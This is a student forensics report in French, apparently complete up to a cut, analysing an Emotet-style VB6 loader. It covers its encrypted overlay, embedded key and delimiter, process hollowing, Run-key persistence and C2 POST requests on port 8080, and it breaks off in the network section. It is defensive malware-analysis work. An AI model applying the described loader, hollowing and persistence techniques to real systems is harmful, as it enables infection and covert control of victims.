# Analyse du malware `ocr.bin`

Télécom Paris, 3e année ingénieurs - Forensics des systèmes et réseaux

Auteurs : Jérémy Giudicelli, Thomas Velard - Rapport technique - 16 novembre 2026

---

## 1. Introduction

Ce rapport présente l'analyse statique et dynamique de l'échantillon `ocr.bin`, fourni dans une archive protégée par mot de passe. L'objectif est de comprendre son fonctionnement en appliquant une méthodologie d'analyse de malware, sans reproduire d'activité malveillante.

## 2. Méthodologie et environnement d'analyse

### 2.1 Environnement

- Hôte : Windows (Lenovo Legion 5i), hyperviseur VirtualBox.
- VM d'analyse : REMnux (Ubuntu 24.04, 4 Go de RAM, 4 CPU).
- VM victime : Windows 10 (l'échantillon est un exécutable Windows), branchée sur `malnet` avec REMnux comme passerelle et serveur DNS (section 4.1), presse-papiers entièrement désactivé.

L'intégrité de l'image REMnux a été vérifiée avant l'import, en comparant son SHA-256 à celui publié par le projet (figure 1).

![Figure 1 - Vérification du SHA-256 de l'OVA REMnux](figures/fig01_sha256_remnux.png)

Des vérifications statiques complémentaires (structure de l'overlay, clé et délimiteur, section 3) ont été faites sur une seconde VM d'analyse : Kali Linux sous KVM/libvirt (hôte Ubuntu), sur un réseau libvirt isolé (sans routage ni adresse IP côté hôte), sans dossier partagé, avec presse-papiers, transfert de fichiers SPICE, redirection USB et canaux hôte-invité désactivés, et un snapshot de référence pris avant toute manipulation. Les captures correspondantes sont signalées « (Kali/KVM) ».

### 2.2 Isolation

![Figure 2 - Configuration VirtualBox de la VM d'analyse](figures/fig02_config_virtualbox.png)

La VM a été configurée pour empêcher tout échange avec l'hôte et Internet (figure 2) :

- dossiers partagés, contrôleur USB et audio désactivés ;
- presse-papiers en sens unique, de l'hôte vers l'invité uniquement, pour pouvoir saisir les commandes ; rien ne peut sortir de la VM par ce canal. Cet écart à la consigne (presse-papiers désactivé) est limité à REMnux, où le malware n'est jamais exécuté ;
- carte réseau en réseau interne `malnet`, sans accès à Internet, avec une IP fixe 10.0.0.1 configurée via netplan. REMnux servira à simuler un faux Internet pour la VM victime.

### 2.3 Récupération de l'échantillon et snapshot

L'archive a été téléchargée directement dans la VM REMnux, en navigation privée, avec une carte réseau temporairement en NAT ; le réseau a été coupé (passage sur `malnet`) juste après. L'échantillon n'a donc jamais transité par la machine hôte. Un snapshot `remnux-clean` de REMnux a ensuite été pris avant toute extraction (figure 3). Il sert de point de retour pour la VM d'analyse, utilisée pour l'analyse statique et le reverse engineering ; le malware n'y est jamais exécuté.

L'exécution a lieu uniquement sur la VM victime Windows, qui dispose de ses propres snapshots (section 4.1).

![Figure 3 - Snapshot de référence remnux-clean](figures/fig03_snapshot_remnux_clean.png)

### 2.4 Outils

Analyse statique sous REMnux : `file`, `md5sum`/`sha256sum`, `objdump`, `pedump`, `exiftool`, `diec` (Detect It Easy), `strings`, `xxd` et `capa`. Les sorties de chaque commande sont conservées dans un dossier `static/`. Vérifications complémentaires sous Kali : `rabin2`, `ssdeep`, `xxd -a`. REMnux sert aussi au reverse engineering (Ghidra) et à la partie réseau de l'analyse dynamique : INetSim simule les services Internet et Wireshark capture le trafic de la VM victime.

Outils installés sur la VM victime :

| Outil | Rôle | Partie |
|---|---|---|
| 7-Zip | extraire l'échantillon de l'archive chiffrée | - |
| Procmon (Sysinternals) | enregistrer l'activité : fichiers, registre, processus ; vérifier si l'échantillon relit son propre fichier | 2 |
| Autoruns (Sysinternals) | lister les mécanismes de démarrage automatique (persistance) | 2 |
| Process Explorer (Sysinternals) | suivre l'arborescence des processus en direct | 2 |
| Regshot | photographier le registre avant et après exécution, puis comparer | 2 |
| System Informer | inspecter la mémoire des processus (zones RWX dans `explorer.exe`, signe d'injection) et les mutex | 2 |
| x32dbg + ScyllaHide | déboguer pas à pas en contournant l'anti-débogage de 0x404D00 ; récupérer la charge déchiffrée en mémoire | 4 |

---

## 3. Analyse statique

### 3.1 Type de fichier et empreintes

D'après la commande `file` (figure 4), `ocr.bin` est un exécutable Windows PE32 (x86 32 bits) avec une interface graphique, donc sans console visible. L'extension `.bin` masque sa vraie nature (`.exe`). Le fichier fait 96 535 octets et ne contient que 3 sections. Le champ « MS Windows 4.00 » est la version minimale de Windows déclarée par le linker (subsystem 4.0).

La date affichée par `ls` (10 avril 2015) est la date de modification restaurée depuis l'archive, et non la date de compilation. Celle-ci est donnée par le champ `TimeDateStamp` de l'en-tête PE (section 3.3), qui peut lui-même être falsifié.

![Figure 4 - Type de fichier et empreintes de ocr.bin](figures/fig04_type_empreintes.png)

| Algorithme | Empreinte |
|---|---|
| MD5 | `8baa9b809b591a11af423824f4d9726a` |
| SHA-1 | `29d6161522c7f7f21b35401907c702bddb05ed47` |
| SHA-256 | `6393fe8dd4721190f240e22feeb769675b6194a70cabd5a415c2364686a9089c` |
| ssdeep | `1536:8gVgsgm8VUWq8qt3jhOrpOlVPac2xK2uypKG4lvhGnyVUEom2OEKI:/avzbqTOrpOyc2xKZbcnyVUEof7KI` |

![Empreintes MD5, SHA-1, SHA-256 et ssdeep (Kali/KVM)](figures/kali01_hashes.png)

### 3.2 Recherche sur VirusTotal (hypothèses de travail)

À ce stade, le SHA-256 a été recherché sur VirusTotal (le fichier lui-même n'a pas été envoyé). Les éléments de cette sous-section ne sont pas des résultats de notre analyse : ils proviennent d'analyses automatisées de tiers et sont posés comme des hypothèses, à confirmer ou infirmer dans les sections suivantes.

L'échantillon est détecté par 64 antivirus sur 71 et a été soumis sous des noms comme `emotet.exe`, ce qui oriente vers la famille Emotet (version de 2015).

**Fonctionnement suggéré par VirusTotal.** VirusTotal décrit un loader écrit en Visual Basic 6, qui transporterait une charge utile chiffrée, la déchiffrerait puis l'exécuterait.

- Charge cachée : 51 Ko de données à forte entropie ajoutées après les sections (overlay), vérifié par nos soins en section 3.5.
- API masquées : seule `MSVBVM60.DLL` est importée, les fonctions Windows étant appelées via `DllFunctionCall`, vérifié en section 3.7.
- Fonctions clés (analyse automatique par IA de VirusTotal, non vérifiée, à contrôler en section 6) :
  - `sub_4063c0` relit le fichier (`__vbaFileOpen`, `__vbaGet3`) pour en extraire la charge ;
  - `sub_404d00` reconstruit du shellcode x86 en mémoire ;
  - `sub_40430c` résout dynamiquement les API Windows.

**Comportement observé dans les bacs à sable de VirusTotal** (non vérifié, à contrôler en analyse dynamique) :

- affichage d'un faux message d'erreur Adobe Reader pour tromper la victime ;
- copie dans `%LOCALAPPDATA%\{GUID}.exe` et injection dans `explorer.exe` ;
- communication avec des serveurs C2 désignés par leur adresse IP, sur le port 8080, avec des URL de la forme `http://<IP>:8080/<hex>/<nombre>.php`.

Ces hypothèses orientent la suite : l'overlay et les imports seront vérifiés dans la suite de l'analyse statique, le comportement et les adresses C2 lors de l'analyse dynamique (capture réseau), et les fonctions `sub_...` lors du reverse engineering. Les conclusions du rapport reposent uniquement sur ces vérifications.

### 3.3 Compilateur et en-tête PE

Detect It Easy identifie un programme Visual Basic 6 (SP6, version 6.00.8041) compilé en code natif, avec l'éditeur de liens Microsoft 6.0 (figure 11). Le Rich header le confirme : il contient les entrées `VisualBasic60`, `Utc12_Basic` et `Masm613`, et `rabin2` indique `lang vb`.

L'en-tête PE donne (figure 5) :

- date de compilation (`TimeDateStamp` = `0x551A609F`) : 31 mars 2015, 08:53:51 UTC, cohérente avec la première soumission sur VirusTotal le même jour (`rabin2` l'affiche dans le fuseau horaire de la VM Kali : 04:53:51) ;
- point d'entrée : 0x1430 (soit 0x401430 en mémoire), situé dans `.text` ;
- `ImageBase` 0x400000 ;
- `DllCharacteristics` = 0 : ni ASLR ni DEP, ce qui est habituel pour un exécutable VB6 ;
- répertoires de données présents : `IMPORT` (0x28 octets, soit une seule DLL), `RESOURCE`, `BOUND_IMPORT` et `IAT` (0x164 octets, soit environ 88 fonctions). Pas de TLS, pas de signature (`SECURITY`), pas de .NET (`COM_DESCRIPTOR`) ;
- checksum de l'en-tête (`0xB969`) différent du checksum recalculé sur le fichier (`0x2464C`) : le fichier a vraisemblablement été modifié après l'édition de liens, par exemple par l'ajout de l'overlay ;
- répertoire `DELAY_IMPORT` incohérent : adresse 0 et taille `0xFFFF`. Windows l'ignore, mais cette valeur peut perturber certains outils d'analyse.

![Figure 5 - Date de compilation, point d'entrée et entropie par zone](figures/fig05_compilation_entropie.png)

![rabin2 -I : informations générales (Kali/KVM)](figures/kali02_rabin2_info.png)

![rabin2 -H : Rich header et en-têtes (Kali/KVM)](figures/kali03_rabin2_rich_header.png)

![rabin2 -H : répertoires de données (Kali/KVM)](figures/kali04_rabin2_data_dirs.png)

### 3.4 Métadonnées

`exiftool` confirme la date de compilation et le point d'entrée, et affiche les informations de version déclarées dans les ressources (figure 6). Elles sont incohérentes :

- nom du produit « Goodreads » (un site web de critiques de livres) ;
- éditeur « In CSS3 », et description identique au commentaire : une phrase tronquée tirée d'une documentation CSS (« Note : In CSS3, the text-decoration property is... ») ;
- nom interne `Callstb` et nom d'origine `NOFAstb.exe`, sans rapport avec le produit ;
- aucune signature numérique.

Ces champs ne décrivent aucun logiciel réel : ils ont vraisemblablement été remplis avec du texte aléatoire pour donner au fichier une apparence de programme ordinaire.

On note aussi que la date de modification du fichier (10 avril 2015, 10:21:28) correspond exactement à la date de première observation « dans la nature » indiquée par VirusTotal.

![Figure 6 - Métadonnées de ocr.bin (exiftool)](figures/fig06_exiftool.png)

### 3.5 Sections et overlay

Les trois sections ont des noms et des permissions standards (figure 7) : `.text` en lecture/exécution, `.data` en lecture/écriture, `.rsrc` en lecture seule. C'est la disposition habituelle d'un exécutable VB6. Aucune section n'est à la fois inscriptible et exécutable, et aucun packer connu (UPX...) n'est identifié.

Detect It Easy affiche pourtant un verdict global « packed » (entropie totale de 6,85, figure 5). Le détail par zone montre que ce verdict vient uniquement de l'overlay décrit ci-dessous : les trois sections sont toutes « not packed ». Le binaire n'est donc pas compressé par un packer, mais il transporte des données chiffrées ou compressées.

![Figure 7 - Sections de ocr.bin (pedump)](figures/fig07_sections_pedump.png)

![rabin2 -e et -S : point d'entrée et sections (Kali/KVM)](figures/kali05_rabin2_sections.png)

La dernière section se termine à l'offset 0xB000 (45 056 octets), alors que le fichier en fait 96 535 : 51 479 octets sont ajoutés après les sections (overlay). Windows ne charge pas ces données en mémoire : pour s'en servir, un programme doit relire explicitement le fichier sur le disque.

L'overlay a été extrait dans `overlay.bin` (figure 8) avec `tail -c +45057 ocr.bin > overlay.bin`. Son entropie est de 7,93 sur 8, contre 5,4 à 5,7 pour les sections. Une valeur aussi proche du maximum indique un contenu chiffré ou compressé, sans permettre de distinguer les deux.

| Overlay | Valeur |
|---|---|
| Taille | 51 479 octets |
| MD5 | `01be9975fd7234e033d378c5ca035bd2` |
| SHA-256 | `25d8ec7b535ce47ce8adf6d8d0e962be9d6f518a82d5b971124506984a1aecb5` |

![Figure 8 - Overlay extrait : taille, entropie et SHA-256](figures/fig08_overlay_entropie.png)

![Extraction et empreintes de l'overlay (Kali/KVM)](figures/kali06_overlay_extraction.png)

L'examen de l'overlay avec `xxd -a` révèle une structure précise : une zone de zéros, puis un bloc encadré par deux délimiteurs identiques.

| Offset dans l'overlay | Contenu |
|---|---|
| 0x000 - 0x4E9 | Zéros (1 258 octets de bourrage) |
| 0x4EA - 0x4FF | Délimiteur ASCII `5665778782565768827838` |
| 0x500 - 0xC8FF | Bloc chiffré de 50 176 octets |
| 0xC900 - 0xC916 | Même délimiteur, suivi d'un octet nul |

Ce format est celui des « crypters » VB6 : le programme relit son propre fichier et extrait ce qui se trouve entre les deux délimiteurs. Le contenu du bloc est analysé en section 6.2.

![Structure de l'overlay : zéros, délimiteurs et bloc chiffré (Kali/KVM)](figures/kali07_overlay_structure.png)

### 3.6 Chaînes de caractères

Les chaînes ASCII (562) et UTF-16 (268) ont été extraites avec `strings`, puis filtrées sur des mots-clés suspects (figure 9). Peu de chaînes ressortent, ce qui est attendu pour un programme dont la charge est chiffrée. Aucune URL, adresse IP, clé de registre ou commande n'apparaît en clair.

**API Windows déclarées dans le code VB6.** Autour de la chaîne `USER32` (déclaration `Declare ... Lib "user32"`), on trouve :

- `CallWindowProcA` : un programme VB6 n'a normalement aucune raison d'appeler cette fonction. Elle est en revanche souvent détournée en VB6 pour exécuter du shellcode, en lui passant l'adresse d'un tableau d'octets. Hypothèse : c'est l'usage qui en est fait ici, à confirmer en reverse engineering ;
- `PatBlt` : fonction de dessin (GDI), dont le rôle reste à déterminer (leurre possible).

**Clé et délimiteur stockés dans le programme.** Les chaînes UTF-16, donc des constantes du code VB6, contiennent :

- `5665778782565768827838` : le délimiteur qui encadre le bloc chiffré de l'overlay (section 3.5) ;
- `57576736879580478257258376974939` : une chaîne de 32 chiffres, qui est la clé de déchiffrement du bloc (section 6.2).

Le programme contient donc tout ce qu'il faut pour retrouver la charge utile dans son propre fichier et la déchiffrer.

**Autres chaînes.**

- `NOFAstb.exe` (UTF-16) : il s'agit du nom d'origine déclaré dans les informations de version (figure 6). Rien n'indique pour l'instant qu'un fichier de ce nom soit créé à l'exécution.
- `MSVBVM60.DLL`, `VBA6.DLL` : runtime Visual Basic 6.
- `NR78RECmains`, `HREJjfdj`, `anyjkstykuk`, `KRujrykrtjmf` : identifiants aléatoires, probablement les noms du projet, des formulaires ou des modules, rendus illisibles par le générateur.
- `Picture1` : nom par défaut d'un contrôle PictureBox.
- `Js1hNs`, `KsbrNs`, `Ms&nLs`... : ce ne sont pas des chaînes de texte, mais des adresses `0x73xxxxxx` de fonctions de `MSVBVM60` précalculées dans la table d'imports liée (`BOUND_IMPORT`). Elles ne sont pas significatives.
- Les correspondances `WWW` obtenues en cherchant `www` sont des faux positifs (suites de « W »).

![Figure 9 - Début de l'overlay (zéros) et chaînes significatives](figures/fig09_overlay_chaines.png)

![Premières chaînes ASCII (Kali/KVM)](figures/kali08_strings_ascii.png)

![Recherche des DLL et des URL (Kali/KVM)](figures/kali09_strings_dll_url.png)

![Clé, délimiteur et API déclarées (Kali/KVM)](figures/kali10_key_delimiter_api.png)

### 3.7 Imports

La seule bibliothèque importée est `MSVBVM60.DLL`, le moteur d'exécution de VB6. Les fonctions retenues (figure 10) sont les suivantes :

- `__vbaFileOpen`, `__vbaGet3`, `__vbaFileClose` : le programme ouvre et lit un fichier. L'analyse statique ne permet pas de savoir lequel. Hypothèse : il relit son propre exécutable pour récupérer l'overlay, ce qui expliquerait la présence de celui-ci et celle du délimiteur dans ses chaînes ;
- `__vbaRedim`, `__vbaRedimPreserve`, `__vbaAryConstruct2`, `__vbaAryLock` : manipulation de tableaux d'octets en mémoire ;
- `DllFunctionCall` : appel de fonctions Windows chargées à l'exécution, donc absentes de la table d'imports. C'est ainsi que VB6 appelle `CallWindowProcA`, trouvée dans les chaînes.

![Figure 10 - Imports suspects de MSVBVM60.DLL](figures/fig10_imports.png)

### 3.8 Capacités détectées par capa

capa relève trois comportements, tous situés à l'adresse 0x404D00, c'est-à-dire la fonction `sub_404d00` signalée par VirusTotal (figures 11 et 12) :

- anti-débogage : lecture du drapeau `PEB.BeingDebugged` ;
- parcours de `PEB.Ldr` et recherche de l'adresse de `kernel32` : le code retrouve lui-même les fonctions Windows, sans passer par la table d'imports.

Le programme ne contient par ailleurs que 11 fonctions, ce qui correspond à un programme très simple.

Ces techniques sont habituellement celles d'un shellcode, et non d'un programme VB6. capa analyse ici le code du programme lui-même, et non une charge déchiffrée. Deux interprétations sont possibles, que le reverse engineering devra départager :

- un shellcode est présent en clair dans `.text`, par exemple sous forme de constantes manipulées par `sub_404d00` ;
- le code VB6 effectue lui-même ces vérifications.

Le reverse engineering tranche (section 6.2) : le code à 0x404D00 écrit un shellcode chiffré, et le shellcode déchiffré ne contient ni lecture de `BeingDebugged` ni parcours de `PEB.Ldr`. Ces détections sont vraisemblablement des faux positifs.

![Figure 11 - Detect It Easy et résumé de capa](figures/fig11_die_capa.png)

![Figure 12 - capa en mode détaillé : 11 fonctions, capacités à 0x404D00](figures/fig12_capa_detail.png)

### 3.9 Conclusion de l'analyse statique

**Faits établis.**

- Programme VB6 natif de 11 fonctions, sans packer, important uniquement `MSVBVM60.DLL` et appelant les API Windows via `DllFunctionCall` (dont `CallWindowProcA`).
- 51 479 octets d'overlay à entropie quasi maximale (7,93), structurés en zéros + délimiteur + bloc chiffré de 50 176 octets + délimiteur.
- Le délimiteur et une clé de 32 chiffres sont stockés en clair (UTF-16) dans le programme.
- Présence de fonctions de lecture de fichier et de manipulation de tableaux d'octets.
- Code d'anti-débogage et de résolution d'API via le PEB à 0x404D00.

**Interprétation (hypothèse).** Ces éléments sont cohérents avec un loader en deux étages : le programme VB6 relirait son propre fichier, isolerait le bloc entre les délimiteurs, le déchiffrerait avec la clé, puis l'exécuterait en mémoire via un shellcode lancé par `CallWindowProcA`. Aucune trace de persistance, d'injection ou de communication réseau n'apparaît dans le loader ; si ces fonctions existent, elles se trouvent dans la charge chiffrée. Cette interprétation reste à confirmer par l'analyse dynamique et le reverse engineering.

**Techniques d'obfuscation et de protection.**

- Observées : données chiffrées en overlay, encadrées par des délimiteurs ; API absentes de la table d'imports (`DllFunctionCall`, résolution via le PEB) ; détection de débogueur ; extension `.bin` masquant un exécutable ; métadonnées factices (produit « Goodreads », description tirée d'une documentation CSS3) ; noms de projet et de modules aléatoires ; répertoire `DELAY_IMPORT` altéré.
- Supposée : exécution de shellcode en mémoire via `CallWindowProcA`.

---

## 4. Analyse dynamique

**Hypothèses à tester suite à l'analyse statique.**

1. Le programme relit son propre fichier (à observer avec Procmon : ouverture de `ocr.exe` en lecture).
2. Il déchiffre l'overlay et l'exécute en mémoire (allocation mémoire exécutable, apparition de nouveaux processus).
3. La charge se copie dans `%LOCALAPPDATA%` et s'injecte dans `explorer.exe`, comme dans les bacs à sable de VirusTotal.
4. Elle installe une persistance. Aucune clé Run n'apparaît dans les rapports VirusTotal : le mécanisme est à rechercher (registre, tâches planifiées, dossier de démarrage).
5. Elle tente de contacter des serveurs C2 par adresse IP sur le port 8080.
6. Le nom `NOFAstb.exe` apparaît éventuellement sur le système.

### 4.1 Préparation de l'environnement

**Réseau.** Les deux VM sont reliées par le réseau interne `malnet`, en adresses fixes :

- REMnux : 10.0.0.1/24 (configurée via netplan, DHCP désactivé) ;
- victime Windows : 10.0.0.2/24, avec passerelle et DNS sur 10.0.0.1. Tout le trafic de la victime, y compris vers les adresses des C2, est donc envoyé à REMnux.

Tests de connectivité (figure 13) :

- victime vers REMnux : le ping répond ;
- victime vers 8.8.8.8 : échec, la victime n'a aucun accès à Internet.

Un snapshot `Victime-clean` de la VM isolée et outillée a ensuite été pris.

![Figure 13 - Configuration IP de la victime et ping vers REMnux](figures/fig13_ipconfig_ping.png)

**Faux Internet.** Sur REMnux, INetSim écoute sur 10.0.0.1 et répond à toutes les requêtes DNS avec cette adresse. Le malware contactant ses C2 directement par adresse IP, sans résolution DNS, des redirections iptables ont été ajoutées :

- le port 8080 (celui des C2 supposés) est redirigé vers le serveur web d'INetSim sur le port 80 ;
- tout autre trafic TCP et UDP est redirigé vers les services locaux de REMnux.

Ainsi, quelle que soit l'adresse IP visée, la connexion aboutit sur REMnux, où elle est enregistrée par Wireshark.

**Transfert de l'échantillon, sans passer par l'hôte.**

1. Sur REMnux, `ocr.bin` est recompressé dans une archive protégée par mot de passe, puis servi par un serveur web temporaire (`python3 -m http.server 8000`).
2. Sur la victime, l'archive est téléchargée depuis `http://10.0.0.1:8000/ocr.zip` (en forçant `http://`, le navigateur tentant d'abord une connexion HTTPS).
3. L'archive est extraite avec 7-Zip dans `C:\Users\victim\Downloads\ocr\`. Le SHA-256 du fichier extrait est identique à celui de l'échantillon d'origine (figure 14) : il n'a pas été altéré pendant le transfert.
4. Le fichier est renommé `ocr.exe`, pour que Windows l'exécute.
5. Le serveur web de REMnux est arrêté.

![Figure 14 - SHA-256 de l'échantillon après transfert sur la victime](figures/fig14_sha256_victime.png)

**Point de restauration.** Un snapshot `Victime-pre-exec` a été pris : VM allumée, échantillon présent mais jamais lancé. C'est le point de retour après chaque exécution.

### 4.2 Exécution

Avant l'exécution, INetSim est lancé sur REMnux, ainsi qu'une capture Wireshark sur son interface `malnet` : tout le trafic émis par la victime y est enregistré. Sur la victime, Procmon enregistre l'activité, Regshot a pris un premier cliché du registre, et System Informer affiche les processus (figure 15). `ocr.exe` est ensuite lancé par double-clic.

![Figure 15 - Dispositif d'observation : victime à gauche (System Informer, Procmon, Regshot), REMnux à droite (INetSim à l'écoute sur 10.0.0.1)](figures/fig15_dispositif.png)

### 4.3 Leurre

Dès le lancement, une fenêtre d'erreur imitant Adobe Reader s'affiche (figure 16) : le fichier « ocr » serait un document endommagé. Ce faux message fait croire à la victime qu'elle a ouvert un PDF corrompu, et l'incite à ne pas s'inquiéter, alors que le programme continue de s'exécuter en arrière-plan. Le comportement signalé par VirusTotal est confirmé. Le reverse engineering montre que ce message est produit par la charge déchiffrée, et non par le loader VB6 (section 6.3).

![Figure 16 - Faux message d'erreur Adobe Reader affiché à l'exécution](figures/fig16_leurre_adobe.png)

### 4.4 Processus

L'arborescence des processus de Procmon (figure 17) montre :

- `ocr.exe` (PID 5780), lancé par `Explorer.EXE` lors du double-clic ;
- un second `ocr.exe` (PID 8328), créé par le premier : le malware se relance lui-même ;
- les deux processus portent les métadonnées factices de l'échantillon (« Note : In CSS3... », éditeur « In CSS3 ») et ont tous deux une heure de fin : ils se terminent peu après leur lancement.

Aucun autre processus n'est créé par le malware : la copie `{47EBD130-...}.exe` n'est pas lancée pendant la session, elle ne l'est qu'à la prochaine ouverture de session via la clé Run.

**Interprétation (hypothèse).** Se relancer soi-même est une technique courante des loaders : le second processus, créé suspendu, peut recevoir la charge déchiffrée à la place de son code d'origine (process hollowing). Par ailleurs, les connexions vers les C2 se répètent pendant plusieurs minutes alors que les deux `ocr.exe` se terminent rapidement : si ces connexions se poursuivent après leur fin, le code malveillant s'exécute forcément dans un autre processus. Cela corroborerait l'injection dans `explorer.exe` signalée par VirusTotal, sans la prouver.

Nous avons tenté d'identifier le processus à l'origine des connexions, avec les événements TCP Connect de Procmon puis avec `Get-NetTCPConnection` sous PowerShell, sans résultat. Les connexions sont très brèves (les 11 tentatives tiennent en 0,3 s, une fois par minute), ce qui les rend difficiles à saisir. L'injection dans `explorer.exe` reste donc, à ce stade, une hypothèse non vérifiée ; le reverse engineering pourra la confirmer en recherchant des appels comme `WriteProcessMemory` ou `CreateRemoteThread`. Elle l'est en section 6.3.

![Figure 17 - Arborescence des processus (Procmon) : ocr.exe se relance puis les deux instances se terminent](figures/fig17_processus.png)

### 4.5 Activité du premier ocr.exe

Les opérations du processus initial (PID 5780) ont été isolées dans Procmon (figure 18). Elles se déroulent dans cet ordre :

1. chargement de l'image `ocr.exe` (Load Image) ;
2. plusieurs ouvertures de son propre fichier pour en lire les informations (propriétaire, date de création) ;
3. lecture de la taille du fichier (`QueryStandardInformation`), puis deux lectures de son propre exécutable (`ReadFile`), à partir de l'offset 0 puis de l'offset 32 768 ;
4. création d'un mappage mémoire du fichier (`CreateFileMapping`) ;
5. création du second processus `ocr.exe`, PID 8328 (Process Create).

Le programme relit donc bien son propre fichier sur le disque, ce qui confirme l'hypothèse 1. Cette lecture n'a pas de raison d'être pour un programme ordinaire, que Windows charge déjà en mémoire : elle est cohérente avec la récupération de l'overlay, qui n'est pas chargé par Windows (section 3.5).

![Figure 18 - Opérations du premier ocr.exe : lecture de son propre fichier puis création du second processus](figures/fig18_activite_pid5780.png)

**Lecture complète par le second processus.** Le second `ocr.exe` (PID 8328) relit à son tour l'exécutable, cette fois en entier, par blocs de 16 384 octets (figure 19) :

| Offset | Longueur | Zone du fichier |
|---|---|---|
| 0 | 16 384 | en-têtes et `.text` |
| 16 384 | 16 384 | `.text` |
| 32 768 | 16 384 | `.data`, `.rsrc`, début de l'overlay (45 056) |
| 49 152 | 16 384 | overlay |
| 65 536 | 16 384 | overlay |
| 81 920 | 14 615 | fin de l'overlay (81 920 + 14 615 = 96 535) |
| 96 535 | - | END OF FILE |

La lecture s'arrête exactement à la fin du fichier (96 535 octets) : les 51 479 octets de l'overlay sont intégralement lus par le second processus. C'est la preuve dynamique que le programme récupère les données chiffrées identifiées en analyse statique. Leur déchiffrement et leur exécution sont établis en reverse engineering (section 6.2).

![Figure 19 - Le second ocr.exe (PID 8328) lit son exécutable jusqu'à la fin, overlay compris](figures/fig19_lecture_pid8328.png)

**Bibliothèques chargées par le second processus.** Les opérations Load Image du PID 8328 (figure 20) montrent d'abord les DLL `wow64*` : le programme 32 bits s'exécute dans la couche de compatibilité de Windows 64 bits. Parmi les bibliothèques chargées ensuite, plusieurs correspondent aux comportements observés :

- `advapi32.dll` : accès au registre, nécessaire pour écrire la clé Run ;
- `shell32.dll`, `shlwapi.dll` : manipulation de chemins et de dossiers utilisateur, comme `AppData\Local` où la copie est déposée ;
- `user32.dll` : interface graphique, dont les boîtes de dialogue comme le faux message d'Adobe Reader ;
- `ws2_32.dll` : Winsock, la bibliothèque réseau de Windows. Le second processus se dote donc de capacités réseau ;
- `bcryptprimitives.dll` : primitives cryptographiques, ce qui pourrait servir au déchiffrement de l'overlay ou au chiffrement des données envoyées au C2 (hypothèse).

![Figure 20 - DLL chargées par le second ocr.exe (PID 8328)](figures/fig20_dll_pid8328.png)

**Comparaison des deux processus.** La comparaison des Load Image des deux instances (figure 21) révèle deux différences :

- taille de l'image principale : le PID 5780 charge `ocr.exe` avec une taille de 0xB000, qui correspond exactement à l'exécutable sur disque (fin de `.rsrc` à 0x9000 + 0x2000). Le PID 8328 charge le même chemin, à la même adresse 0x400000, mais avec une taille de 0x10000 ;
- moteur VB6 : le PID 5780 charge `msvbvm60.dll` juste après `apphelp.dll`, comme tout programme Visual Basic 6. Le PID 8328 passe directement de `apphelp.dll` à `advapi32.dll` : il ne charge pas le moteur VB6 (figure 20).

Le second processus porte donc le nom `ocr.exe`, mais n'exécute pas le programme VB6 d'origine : l'image en mémoire n'a ni la même taille, ni les mêmes dépendances. Ce constat est cohérent avec la technique du process hollowing : le loader crée une copie de lui-même, puis remplace son contenu en mémoire par la charge déchiffrée depuis l'overlay, ici une image de 64 Ko. C'est la charge, et non le loader, qui charge ensuite `ws2_32.dll` pour communiquer.

Le reverse engineering apporte la confirmation : la charge déchiffrée (`payload.bin`, section 6.2) a une `ImageBase` de 0x400000 et ses sections s'étendent jusqu'à 0x410000, soit une image de 0x10000 octets, exactement la taille observée pour le PID 8328. Elle est écrite en C et n'utilise pas le moteur VB6.

![Figure 21 - Chargement de l'image principale : 0xB000 et msvbvm60.dll pour le PID 5780, 0x10000 sans msvbvm60.dll pour le PID 8328](figures/fig21_comparaison_load_image.png)

### 4.6 Registre et persistance

Regshot a été utilisé pour comparer le registre avant et après l'exécution : rien de notable n'est ressorti de cette comparaison. Autoruns révèle pourtant une entrée de démarrage automatique (figure 23) :

- clé : `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` ;
- nom de la valeur : `{47EBD130-D7F3-90AD-6E30-172749A388CE}`, en forme de GUID ;
- programme lancé (figure 24) : `C:\Users\victim\AppData\Local\{47EBD130-D7F3-90AD-6E30-172749A388CE}.exe`. Le fichier porte le même GUID que la valeur de registre ;
- ce fichier a la même taille (94 Ko), la même version (1.00.0065), la même description (« Note : In CSS3, the text-decoration property... ») et le même éditeur non vérifié (« In CSS3 ») que `ocr.bin` (section 3.4). Il s'agit donc vraisemblablement d'une copie de l'échantillon ;
- il a été créé le 16/11/2026 à 11:48, c'est-à-dire au moment de l'exécution ;
- il affiche une icône de document PDF Adobe, cohérente avec le faux message d'erreur Adobe Reader : le malware se fait passer pour un PDF.

Le malware se copie dans le profil de l'utilisateur et s'y fait relancer à chaque ouverture de session. Placée dans HKCU, cette persistance ne nécessite aucun droit administrateur. L'écart avec Regshot n'est pas expliqué à ce stade ; une hypothèse est que la clé a été écrite après le second cliché.

**Écriture de registre par le second processus.** Procmon enregistre une écriture (`RegSetValue`) du PID 8328 sous `HKLM\System\CurrentControlSet\...` (figure 22) : une valeur binaire de 24 octets. Ses 8 premiers octets (`36 32 45 07 B8 75 DD 01`), lus comme une date Windows (FILETIME), donnent le 16/11/2026 à 10:48:34 UTC, soit 11:48 heure locale : l'instant exact de l'exécution.

Ce format (24 octets commençant par un horodatage, sous `CurrentControlSet`) correspond vraisemblablement au Background Activity Moderator (`Services\bam`), où Windows note lui-même la dernière exécution de chaque programme. Cette écriture n'est donc pas une action du malware mais un artefact forensique : elle prouve après coup que `ocr.exe` a été exécuté, et à quelle heure. [À compléter] Chemin complet de la clé (colonne Path) pour confirmer qu'il s'agit bien de `bam`.

![Figure 22 - Écriture de registre du PID 8328 : horodatage de l'exécution](figures/fig22_regsetvalue_bam.png)

![Figure 23 - Entrée de persistance dans la clé Run, détectée par Autoruns](figures/fig23_autoruns_run.png)

![Figure 24 - Détail de l'entrée : chemin complet, taille, date et version](figures/fig24_detail_persistance.png)

### 4.7 Réseau

**Serveurs contactés.** Après le lancement (à partir de 145 s depuis le début de la capture), la victime ouvre des connexions TCP vers 11 adresses IP distinctes, toutes sur le port 8080 (figure 25). Aucune requête DNS ne les précède : les adresses sont codées en dur dans le malware. Ce sont exactement les 11 adresses listées par VirusTotal, qui sont donc confirmées par notre propre capture.

La séquence se répète à l'identique toutes les 60 secondes environ (vers 145, 205, 266 puis 326 s), dans le même ordre : le malware parcourt sa liste de serveurs C2 jusqu'à obtenir une réponse qu'il juge valide. Les réponses génériques d'INetSim ne le satisfont pas, ce qui explique qu'il recommence.

![Figure 25 - Tentatives de connexion vers les 11 serveurs C2 (port 8080)](figures/fig25_connexions_c2.png)

**Requêtes HTTP.** Chaque connexion transporte une requête POST vers la même URL (figure 26) :

```
POST http://<IP>:8080/2ded89d6/-1635228531.php
```

